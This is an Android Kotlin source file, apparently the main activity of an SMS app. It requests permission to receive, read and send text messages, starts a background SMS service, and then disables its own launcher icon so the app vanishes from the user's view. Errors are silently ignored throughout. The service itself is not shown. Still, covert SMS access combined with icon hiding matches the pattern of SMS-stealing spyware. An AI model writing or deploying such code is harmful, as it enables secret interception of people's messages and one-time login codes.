package com.example.smsservice

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle

class MainActivity : Activity() {

    private val REQ_CODE = 100
    private val required = listOf(
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (hasAllPermissions()) {
            startSmsService()
            hideLauncherIcon()
            finish()
        } else {
            requestMissingPermissions()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startSmsService()
        hideLauncherIcon()
        finish()
    }

    private fun hasAllPermissions(): Boolean {
        for (p in required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) return false
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) !=
            PackageManager.PERMISSION_GRANTED) {
            return false
        }
        return true
    }

    private fun requestMissingPermissions() {
        val toRequest = mutableListOf<String>()
        for (p in required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(p)
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) !=
            PackageManager.PERMISSION_GRANTED) {
            toRequest.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        if (toRequest.isNotEmpty()) {
            requestPermissions(toRequest.toTypedArray(), REQ_CODE)
        }
    }

    private fun startSmsService() {
        try {
            val i = Intent(this, SmsForegroundService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(i)
            } else {
                startService(i)
            }
        } catch (_: Exception) {
        }
    }

    private fun hideLauncherIcon() {
        try {
            val alias = ComponentName(packageName, "$packageName.MainLauncher")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {
        }
    }
}
